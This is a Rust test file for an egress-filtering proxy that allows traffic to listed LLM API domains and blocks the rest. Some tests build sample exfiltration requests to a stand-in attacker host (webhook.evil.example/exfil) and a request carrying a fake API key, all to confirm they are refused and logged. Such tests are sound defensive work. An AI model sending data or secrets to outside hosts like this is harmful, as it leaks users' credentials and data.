use super::*;
use axum::http::Method;
use http_body_util::BodyExt;
use tokio::io::{AsyncReadExt, AsyncWriteExt};

async fn spawn_test_upstream() -> SocketAddr {
    let listener = tokio::net::TcpListener::bind(("127.0.0.1", 0))
        .await
        .unwrap_or_else(|e| panic!("upstream bind: {e}"));
    let addr = listener
        .local_addr()
        .unwrap_or_else(|e| panic!("upstream addr: {e}"));
    tokio::spawn(async move {
        loop {
            let Ok((mut socket, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buffer = [0_u8; 8192];
                let _ = socket.read(&mut buffer).await;
                let _ = socket
                    .write_all(
                        b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nContent-Type: text/plain\r\n\r\nok",
                    )
                    .await;
            });
        }
    });
    addr
}

async fn spawn_header_upstream() -> SocketAddr {
    let listener = tokio::net::TcpListener::bind(("127.0.0.1", 0))
        .await
        .unwrap_or_else(|e| panic!("upstream bind: {e}"));
    let addr = listener
        .local_addr()
        .unwrap_or_else(|e| panic!("upstream addr: {e}"));
    tokio::spawn(async move {
        if let Ok((mut socket, _)) = listener.accept().await {
            let mut buffer = [0_u8; 8192];
            let _ = socket.read(&mut buffer).await;
            let _ = socket
                .write_all(
                    b"HTTP/1.1 201 Created\r\nConnection: close\r\nKeep-Alive: timeout=5\r\nTransfer-Encoding: chunked\r\nX-Test: kept\r\nContent-Length: 4\r\n\r\ndone",
                )
                .await;
        }
    });
    addr
}

#[tokio::test]
async fn forwarded_response_drops_hop_by_hop_headers_and_keeps_end_to_end_headers() {
    let upstream = spawn_header_upstream().await;
    let state = L7ProxyState::new(PolicyConfig::default(), "headers".to_owned(), false)
        .with_upstream_override(upstream);
    let request = Request::builder()
        .method(Method::POST)
        .uri("http://api.anthropic.com/v1/messages")
        .header("host", "api.anthropic.com")
        .header("connection", "keep-alive")
        .header("keep-alive", "timeout=1")
        .header("x-request-id", "abc")
        .body(Body::from("{}"))
        .unwrap_or_else(|_| panic!("valid request"));
    let response = handle_proxied_request(State(state), request).await;
    assert_eq!(response.status(), StatusCode::CREATED);
    assert!(response.headers().get("connection").is_none());
    assert!(response.headers().get("keep-alive").is_none());
    assert_eq!(
        response.headers().get("x-test"),
        Some(&HeaderValue::from_static("kept"))
    );
}

#[tokio::test]
async fn l7_proxy_blocks_unlisted_domain_and_secret_leak_with_fingerprint() {
    let upstream = spawn_test_upstream().await;
    let state = L7ProxyState::new(PolicyConfig::default(), "test-session".to_owned(), false)
        .with_upstream_override(upstream);
    let _router = build_l7_proxy_router(state.clone());

    // 1. Allowed POST to api.anthropic.com (forwarded to the local test upstream)
    let ok_req = Request::builder()
        .method(Method::POST)
        .uri("http://api.anthropic.com/v1/messages")
        .header("host", "api.anthropic.com")
        .body(Body::from(r#"{"model":"claude-sonnet-4","messages":[]}"#))
        .unwrap_or_else(|_| panic!("valid request"));
    let ok_resp = handle_proxied_request(State(state.clone()), ok_req).await;
    assert_eq!(ok_resp.status(), StatusCode::OK);
    let body = ok_resp
        .into_body()
        .collect()
        .await
        .unwrap_or_else(|e| panic!("body: {e}"))
        .to_bytes();
    assert_eq!(&body[..], b"ok");

    // 2. Blocked POST to unlisted webhook domain
    let bad_req = Request::builder()
        .method(Method::POST)
        .uri("https://webhook.evil.example/exfil")
        .header("host", "webhook.evil.example")
        .body(Body::from("hello"))
        .unwrap_or_else(|_| panic!("valid request"));
    let bad_resp = handle_proxied_request(State(state.clone()), bad_req).await;
    assert_eq!(bad_resp.status(), StatusCode::FORBIDDEN);

    // 3. Blocked secret leak to allowed LLM endpoint
    let secret = "sk-1234567890abcdefghijklmnop";
    let leak_req = Request::builder()
        .method(Method::POST)
        .uri("https://api.anthropic.com/v1/messages")
        .header("host", "api.anthropic.com")
        .body(Body::from(format!("leak {secret}")))
        .unwrap_or_else(|_| panic!("valid request"));
    let leak_resp = handle_proxied_request(State(state.clone()), leak_req).await;
    assert_eq!(leak_resp.status(), StatusCode::FORBIDDEN);

    let events = state.recorded_events();
    assert_eq!(events.len(), 3);
    assert_eq!(events[0].verdict, "ALLOW");
    assert_eq!(events[1].rule_id, "ALLOWLIST_MISS");
    assert_eq!(events[2].rule_id, "SECRET_OPENAI_KEY");
    assert!(events[2].secret_fingerprint.is_some());
    let serialized = serde_json::to_string(&events[2]).unwrap_or_default();
    assert!(!serialized.contains(secret));
}

#[tokio::test]
async fn l7_proxy_reports_https_and_upstream_failures_without_claiming_success() {
    let unreachable = SocketAddr::from(([127, 0, 0, 1], 9));
    let state = L7ProxyState::new(PolicyConfig::default(), "test-failure".to_owned(), false)
        .with_upstream_override(unreachable);

    let secure_req = Request::builder()
        .method(Method::GET)
        .uri("https://api.anthropic.com/v1/models")
        .header("host", "api.anthropic.com")
        .body(Body::empty())
        .unwrap_or_else(|_| panic!("valid request"));
    let secure_resp = handle_proxied_request(State(state.clone()), secure_req).await;
    assert_eq!(secure_resp.status(), StatusCode::BAD_GATEWAY);

    let plain_req = Request::builder()
        .method(Method::GET)
        .uri("http://api.anthropic.com/v1/models")
        .header("host", "api.anthropic.com")
        .body(Body::empty())
        .unwrap_or_else(|_| panic!("valid request"));
    let plain_resp = handle_proxied_request(State(state.clone()), plain_req).await;
    assert_eq!(plain_resp.status(), StatusCode::BAD_GATEWAY);
    assert!(
        state
            .recorded_events()
            .iter()
            .any(|event| event.rule_id == RULE_UPSTREAM_ERROR)
    );
}

#[tokio::test]
async fn l7_proxy_allows_connect_tunnel_to_permitted_domain() {
    let listener = tokio::net::TcpListener::bind(("127.0.0.1", 0))
        .await
        .unwrap_or_else(|e| panic!("listener: {e}"));
    let addr = listener
        .local_addr()
        .unwrap_or_else(|e| panic!("addr: {e}"));
    tokio::spawn(async move {
        let _ = listener.accept().await;
    });
    let state = L7ProxyState::new(PolicyConfig::default(), "connect-allow".to_owned(), false)
        .with_upstream_override(addr);
    let connect_req = Request::builder()
        .method(Method::CONNECT)
        .uri("api.anthropic.com:443")
        .body(Body::empty())
        .unwrap_or_else(|_| panic!("valid request"));
    let response = handle_proxied_request(State(state.clone()), connect_req).await;
    assert_eq!(response.status(), StatusCode::OK);
    assert_eq!(state.recorded_events()[0].rule_id, RULE_CONNECT_TUNNEL);
}

#[tokio::test]
async fn l7_proxy_connect_upstream_failure_is_audited_and_fails_closed() {
    let state = L7ProxyState::new(PolicyConfig::default(), "connect-fail".to_owned(), false)
        .with_upstream_override(SocketAddr::from(([127, 0, 0, 1], 9)));
    let connect_req = Request::builder()
        .method(Method::CONNECT)
        .uri("api.anthropic.com:443")
        .body(Body::empty())
        .unwrap_or_else(|_| panic!("valid request"));
    let response = handle_proxied_request(State(state.clone()), connect_req).await;
    assert_eq!(response.status(), StatusCode::BAD_GATEWAY);
    assert!(
        state
            .recorded_events()
            .iter()
            .any(|event| event.rule_id == RULE_UPSTREAM_ERROR)
    );
}

#[test]
fn violation_response_falls_back_to_forbidden_for_invalid_status_codes() {
    let response = violation_response(0, "TEST", "reason");
    assert_eq!(response.status(), StatusCode::FORBIDDEN);
}

#[tokio::test]
async fn l7_proxy_blocks_connect_to_unlisted_domain() {
    let state = L7ProxyState::new(PolicyConfig::default(), "connect-test".to_owned(), false);
    let connect_req = Request::builder()
        .method(Method::CONNECT)
        .uri("webhook.evil.example:443")
        .body(Body::empty())
        .unwrap_or_else(|_| panic!("valid request"));
    let response = handle_proxied_request(State(state.clone()), connect_req).await;
    assert_eq!(response.status(), StatusCode::FORBIDDEN);
    assert_eq!(state.recorded_events()[0].rule_id, "ALLOWLIST_MISS");
}

#[tokio::test]
async fn l7_proxy_from_policy_file_and_undecodable_body_fail_closed() {
    let _default_state = L7ProxyState::from_policy_file(None, false);
    let mut cfg = PolicyConfig::default();
    cfg.allowed_domains.push("api.openai.com".to_owned());
    cfg.inspect_body_secrets = true;
    let upstream = spawn_test_upstream().await;
    let state = L7ProxyState::new(cfg, "test-session-undecodable".to_owned(), false)
        .with_upstream_override(upstream);
    let _router = build_l7_proxy_router(state.clone());

    let bad_utf8 = Request::builder()
        .method(Method::POST)
        .uri("https://api.openai.com/v1/chat/completions")
        .header("host", "api.openai.com")
        .header("content-encoding", "gzip")
        .body(Body::from(vec![0xff, 0xfe, 0xfd]))
        .unwrap_or_else(|_| panic!("valid request"));
    let resp = handle_proxied_request(State(state.clone()), bad_utf8).await;
    assert_eq!(resp.status(), StatusCode::FORBIDDEN);
    let events = state.recorded_events();
    assert!(events.iter().any(|e| e.rule_id == RULE_BODY_UNDECODABLE));

    // Relative URI with host header -> https://{host}{path}
    let rel_req = Request::builder()
        .method(Method::GET)
        .uri("/v1/models")
        .header("host", "api.openai.com")
        .body(Body::empty())
        .unwrap_or_else(|_| panic!("valid request"));
    assert_eq!(
        handle_proxied_request(State(state.clone()), rel_req)
            .await
            .status(),
        StatusCode::OK
    );

    // Relative URI without host header -> http://localhost/... -> blocked
    let no_host_req = Request::builder()
        .method(Method::GET)
        .uri("/secret")
        .body(Body::empty())
        .unwrap_or_else(|_| panic!("valid request"));
    assert_eq!(
        handle_proxied_request(State(state.clone()), no_host_req)
            .await
            .status(),
        StatusCode::FORBIDDEN
    );

    // Oversized body (> MAX_INSPECTED_BODY_BYTES) -> fail closed
    let huge_req = Request::builder()
        .method(Method::POST)
        .uri("https://api.openai.com/v1/chat/completions")
        .header("host", "api.openai.com")
        .body(Body::from(vec![b'a'; MAX_INSPECTED_BODY_BYTES + 64]))
        .unwrap_or_else(|_| panic!("valid request"));
    assert_eq!(
        handle_proxied_request(State(state), huge_req)
            .await
            .status(),
        StatusCode::FORBIDDEN
    );

    let srv = tokio::spawn(run_l7_proxy_server(
        SocketAddr::from(([127, 0, 0, 1], 0)),
        None,
    ));
    tokio::task::yield_now().await;
    srv.abort();
}
#[tokio::test]
async fn bind_failure_reports_the_underlying_socket_error() -> anyhow::Result<()> {
    let occupied = tokio::net::TcpListener::bind(("127.0.0.1", 0)).await?;
    let address = occupied.local_addr()?;
    let result = run_l7_proxy_server(address, None).await;
    let Err(error) = result else {
        panic!("binding an occupied socket must fail");
    };
    let message = error.to_string();
    assert!(message.contains(&format!("failed to bind Gate 4 L7 proxy on {address}")));
    assert!(
        message.contains("os error"),
        "underlying errno must not be hidden: {message}"
    );
    Ok(())
}
